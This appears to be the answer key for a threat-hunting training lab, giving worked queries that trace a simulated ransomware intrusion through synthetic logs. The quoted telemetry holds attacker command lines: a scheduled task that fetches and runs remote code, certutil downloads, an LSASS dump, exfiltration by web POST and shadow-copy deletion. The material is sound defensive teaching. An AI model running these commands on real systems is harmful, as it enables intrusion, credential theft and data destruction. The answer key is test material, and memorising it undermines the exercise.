# Answers: Threat Actor Landscape Overview — Intelligence to Hypothesis

Course: TH-200, Module 02. Worked solutions for `../lab/`. Commands assume you are in the
module's `lab/` directory. All counts below come from the committed, deterministic telemetry.

> **One-shot check.** `python3 -I ../answers/solution/run_hunts.py` executes all ten worked
> hypotheses (defined in `solution/hunts.json`) against the lab telemetry and prints a
> PASS/FAIL table. Expected result: **10/10 hunts confirmed the expected activity.** Use it to
> grade yourself after Exercise 6.

---

## Exercise 1 — Read the intel and build the technique list

Extracted from `intel/actor-profile.md` Section 3 (tactic → ID → observable):

| Tactic | ID | Observable |
|--------|----|------------|
| Initial Access | T1566.001 | macro-enabled attachment |
| Execution | T1204.002 | user opens the doc |
| Execution | T1059.001 | Office spawns `powershell.exe` |
| Defense Evasion | T1027 | `-EncodedCommand` base64 blob |
| Persistence | T1053.005 | `schtasks /create` hidden PowerShell |
| Discovery | T1033 | `whoami /all` |
| Discovery | T1087.002 | `net group "Domain Admins" /domain` |
| Discovery | T1016 | `ipconfig /all` |
| Discovery | T1018 | `net view /all /domain` |
| C2 | T1105 | `certutil -urlcache -f http://…` |
| Credential Access | T1003.001 | `rundll32 comsvcs.dll, MiniDump … lsass` |
| Lateral Movement | T1021.002 | type-3 logon to a server |
| Lateral Movement | T1078 | privileged account from unusual host |
| C2 | T1071.001 | periodic low-byte HTTPS beacon |
| Exfiltration | T1567.002 / T1041 | large outbound POST to C2 |
| Impact | T1490 | `vssadmin delete shadows`, `bcdedit … recoveryenabled no` |
| Impact | T1486 | unknown binary encrypts share + ransom note |

**Shape of the heat map:** the matrix lights up **Execution, Persistence, Discovery, Credential
Access, Lateral Movement, C2 and Impact** — a broad, hands-on-keyboard sweep ending in
**Impact** (encryption). That shape says **financially motivated ransomware affiliate**, not
espionage: an APT map would emphasise long-dwell Collection and stealthy C2 and would usually
*lack* the destructive Impact column. Prioritise the discovery → lateral → impact behaviours
because they are the fast, high-consequence part of this actor's playbook.

## Exercise 2 — Falsifiable hypotheses

Model answers (any six, in *expectation · source · query · success · ID* form):

1. *If present, an Office binary parents `powershell.exe`* · sysmon ·
   `ParentImage~WINWORD` + `Image~powershell` · ≥1 hit · **T1566.001/T1059.001**.
2. *An encoded PowerShell command line exists* · sysmon · `Image~powershell` +
   `CommandLine~EncodedCommand` · exactly 1, benign PS excluded · **T1059.001/T1027**.
3. *A scheduled task launches hidden PowerShell* · sysmon · `Image~schtasks` + `/create` +
   `hidden` · 1, GoogleUpdate excluded · **T1053.005**.
4. *Privileged-group enumeration occurs* · sysmon · `CommandLine~Domain Admins` · ≥1 ·
   **T1087.002**.
5. *A LOLBin downloads a file* · sysmon · `Image~certutil` + `CommandLine~urlcache` · 1,
   `-hashfile` excluded · **T1105**.
6. *LSASS is dumped via comsvcs* · sysmon · `CommandLine~comsvcs` + `MiniDump` · 1 ·
   **T1003.001**.
7. *A host logs on to a server over the network* · security · `EventID=4624` + `LogonType=3` ·
   ≥1 on FILESRV-02 · **T1021.002/T1078**.
8. *A periodic small HTTPS beacon leaves the estate* · conn · `id.resp_h=198.51.100.24` +
   `service=ssl` + small `resp_bytes` · ~12 · **T1071.001**.

**Run first:** #6 (comsvcs LSASS dump) or #1 (Office-spawns-PowerShell) — both are
**high-fidelity** (near-zero legitimate use) so they are cheap to triage; leave noisier ones like
"type-3 logon" (lots of benign hits in a real estate) for after you have a patient zero to pivot
from.

## Exercise 3 — Hunt the delivery, find patient zero

```console
$ python3 scripts/hunt.py sysmon --where ParentImage~WINWORD --where Image~powershell \
      --fields UtcTime,Computer,User,CommandLine
UtcTime=2025-10-06 08:04:51.900 | Computer=FINWKS-07 | User=CORP\mbrown | CommandLine=powershell.exe -NoP -NonI -W Hidden -EncodedCommand SQBF...
--- 1 match(es) ---
```

**Patient zero = `FINWKS-07` (user `CORP\mbrown`).** A signed Office app parenting PowerShell is
the delivery behaviour (**T1566.001 / T1204.002 / T1059.001**). Every later hunt pivots to this
host/IP (`10.20.5.37`).

## Exercise 4 — TTP vs IOC

IOC way (hash from the profile):

```console
$ python3 scripts/hunt.py sysmon --where Hashes~a1b2c3 --count
2
```

TTP way (behaviour):

```console
$ python3 scripts/hunt.py sysmon --where Image~powershell --where CommandLine~EncodedCommand --count
1
$ python3 scripts/hunt.py sysmon --where Image~powershell --count      # contrast: plain search
3
```

The behavioural query returns **exactly one** and does **not** flag the benign `Get-ChildItem`
PowerShell on `FINWKS-12` (the plain search returns 3: two malicious + one benign). Decode the
blob:

```console
$ python3 -c "import base64,sys;print(base64.b64decode(sys.argv[1]).decode('utf-16-le'))" \
      SQBFAFgAIAAoAE4AZQB3... 
# (use the actual blob from the event) -> 'echo th200-scarlet-minnow-benign-lab-only; exit'
```

**(a)** The hash hunt (count 2 here) breaks the moment the actor recompiles the payload — a new
build has a new SHA256. **(b)** The hash sits at the **bottom** of the Pyramid of Pain (trivial
to change); the `-EncodedCommand` behaviour sits at the **top** (TTP), so the TTP hunt is both
more durable *and*, here, more precise. **Hunt TTPs, scope with IOCs.** (ATT&CK T1059.001 /
T1027.)

## Exercise 5 — Discovery, persistence, credential access; tune the twins

```console
$ python3 scripts/hunt.py sysmon --where "CommandLine~Domain Admins" --fields Computer,CommandLine
Computer=FINWKS-07 | CommandLine=net.exe group "Domain Admins" /domain      # T1087.002
--- 1 match(es) ---

# Persistence — TUNED so the legit GoogleUpdate task does NOT match:
$ python3 scripts/hunt.py sysmon --where Image~schtasks --where CommandLine~/create --where CommandLine~hidden \
      --fields Computer,CommandLine
Computer=FINWKS-07 | CommandLine=schtasks.exe /create ... /tr "powershell -w hidden -nop -c IEX(iwr http://203.0.113.80/s)" /f
--- 1 match(es) ---                                                         # T1053.005
# (dropping the 'hidden' condition returns 2 — the benign GoogleUpdate task is the twin.)

$ python3 scripts/hunt.py sysmon --where CommandLine~comsvcs --where CommandLine~MiniDump \
      --fields Computer,CommandLine
Computer=FINWKS-07 | CommandLine=rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 712 ...lsass.dmp full
--- 1 match(es) ---                                                         # T1003.001

# Ingress transfer — TUNED so the benign certutil -hashfile does NOT match:
$ python3 scripts/hunt.py sysmon --where Image~certutil --where CommandLine~urlcache --count
1                                                                           # T1105
# (Image~certutil alone returns 2 — the benign -hashfile on FINWKS-12 is the twin.)
```

**The separating argument/verb:** for the scheduled task it is the **hidden-window PowerShell
payload** (`-w hidden` + `IEX(iwr …)`), absent from the legitimate GoogleUpdate task; for
certutil it is the **`-urlcache` download verb** vs the benign **`-hashfile`** verb. The LOLBIN
*image* is identical in both cases — the **arguments** carry the signal.

## Exercise 6 — Correlate: lateral movement + C2 beacon

```console
$ python3 scripts/hunt.py security --where EventID=4624 --where LogonType=3 --where IpAddress=10.20.5.37 \
      --fields Computer,TargetUserName
Computer=FILESRV-02 | TargetUserName=CORP\mbrown
Computer=FILESRV-02 | TargetUserName=CORP\administrator
--- 2 match(es) ---                                       # T1021.002 / T1078

$ python3 scripts/hunt.py conn --where id.resp_h=198.51.100.24 --stats resp_bytes
   12  resp_bytes=540
    1  resp_bytes=1200
--- 13 match(es) in 2 group(s) ---                        # T1071.001 + T1567.002/T1041
```

**Beacon signals:** (1) **many** flows to **one** external host, (2) **regular** ~5-minute spacing
with **small, near-identical** byte counts (712 out / 540 in). **Exfil signal:** a **single**
flow with a **large** outbound volume (`orig_bytes=4718592`, ~4.7 MB) — confirm the matching host
event:

```console
$ python3 scripts/hunt.py sysmon --where CommandLine~Invoke-WebRequest --where CommandLine~198.51.100.24 --count
1
```

Two of the logons are a **privileged** account (`administrator`) from a **workstation** IP — the
mark of stolen-credential lateral movement, not routine admin. This hunt **needed multiple
sources** because the lateral move lives only in logon telemetry, the beacon/exfil only in network
flows, and the dump that made the lateral move possible only in process telemetry — no single log
shows the campaign.

## Exercise 7 — Capstone: timeline, matrix, attribution

**Timeline (FINWKS-07 / `10.20.5.37`, 2025-10-06):**

```
08:02  OUTLOOK.EXE opened (normal)
08:04:33  WINWORD.EXE opens Invoice_Q3_2025.doc         T1566.001 / T1204.002   sysmon ParentImage
08:04:51  powershell -EncodedCommand (Office-spawned)   T1059.001 / T1027       sysmon CommandLine
08:05:10  schtasks /create "OneDriveSync" (hidden PS)    T1053.005               sysmon CommandLine
08:05:40  whoami /all; net group "Domain Admins";        T1033/T1087.002/
          ipconfig /all; net view /all /domain           T1016/T1018            sysmon CommandLine
08:07:30  certutil -urlcache -f http://203.0.113.80      T1105                   sysmon + conn (http)
08:08:15  rundll32 comsvcs MiniDump lsass                T1003.001               sysmon CommandLine
08:08-08:23  12x small SSL beacon -> 198.51.100.24:443    T1071.001               conn (resp_bytes=540)
08:09-08:10  type-3 logon x2 -> FILESRV-02 (mbrown,admin) T1021.002 / T1078       security EID 4624
08:12:00  Invoke-WebRequest POST arch.7z -> C2;           T1567.002 / T1041       sysmon + conn (4.7MB)
08:15:22  vssadmin delete shadows; bcdedit recovery no    T1490                   sysmon CommandLine
08:16:30  svc-update.exe encrypts \Share + RESTORE note   T1486                   sysmon CommandLine
```

**Coverage matrix:** see `solution/hunts.json` for the ten executable hunts (technique → ATT&CK →
source/field → query → expected count); `run_hunts.py` confirms all ten and the exclusions.
Durable mitigations per row are in `content.md` → *Detection and mitigation*.

**Attribution statement (model answer):**

> *The observed TTPs — maldoc-delivered encoded PowerShell, scheduled-task persistence, LOLBin
> discovery and download, comsvcs LSASS dumping, SMB lateral movement, a low-and-slow HTTPS
> beacon, and shadow-copy deletion before encryption — are **consistent** with the SCARLET
> MINNOW profile and with the broader ransomware-affiliate playbook, which we assess with
> **moderate confidence** describes this intrusion. The telemetry proves **what** happened and
> **how**, but **does not** prove **who**: these techniques are widely shared among affiliates,
> access is often bought from brokers, and false flags are possible — so we do not assert SCARLET
> MINNOW as fact, and we flag the C2 IP and payload hash as low-durability indicators likely to
> change.*

The key move is pairing a confidence level with an explicit statement of what the evidence does
and does not establish.

## Self-check quiz

1. **What is the single most useful thing to know about a threat actor for a hunter, and why?**
   Its **motivation** — it predicts behaviour, and behaviour is what you hunt (a ransomware crew
   and an espionage APT do different things in your network).
2. **Distinguish a tactic from a technique in ATT&CK; give an example.** A tactic is the
   adversary's *goal* (e.g. Execution); a technique is *how* they reach it (e.g. T1059.001
   PowerShell). You hunt techniques, not tactics.
3. **What is the difference between a TTP and an IOC, and which is more durable?** An IOC is an
   atomic artefact (hash, IP, domain); a TTP is a behaviour. TTPs are far more durable — the top
   of the Pyramid of Pain — because changing behaviour costs the adversary a playbook rewrite.
4. **Name the levels of the Pyramid of Pain from easiest to hardest for the adversary to
   change.** Hash values → IP addresses → domain names → network/host artifacts → tools → TTPs.
5. **What are the four vertices of the Diamond Model, and what is the model's main operational
   use?** Adversary, Capability, Infrastructure, Victim; its main use is **pivoting** between
   linked events (and recording confidence).
6. **Match each intel level to its consumer: strategic / operational / tactical.** Strategic →
   executives/risk (which actors to prioritise); operational → hunt leads (build hypotheses);
   tactical → analysts/tools (search and scoping).
7. **Rewrite "there might be malware on the network" as a falsifiable hunting hypothesis.** e.g.
   *"If the actor is present, a signed Office binary will appear as the parent of `powershell.exe`
   in process-creation telemetry on ≥1 host"* — testable, with a countable answer.
8. **Why do `vssadmin list shadows` and `vssadmin delete shadows /all /quiet` demand different
   treatment, and how do you tune for it?** Only the second (T1490) is malicious; filter on the
   **verb/arguments** (`delete … /quiet`), not the image, so the benign `list` is excluded.
9. **Give two reasons a matching TTP does not prove which actor is responsible.** Affiliates share
   playbooks and open-source tradecraft; access is resold by brokers; and false flags can be
   planted — so attribution is an assessment with a confidence level, not a fact.
10. **In the lab, how did you separate the C2 beacon from the exfil flow to the same host?** The
    beacon is **many** small, regular SSL flows (`resp_bytes=540`, ~5-min spacing); the exfil is a
    **single** large flow (`orig_bytes` ~4.7 MB) — same destination, different shape.
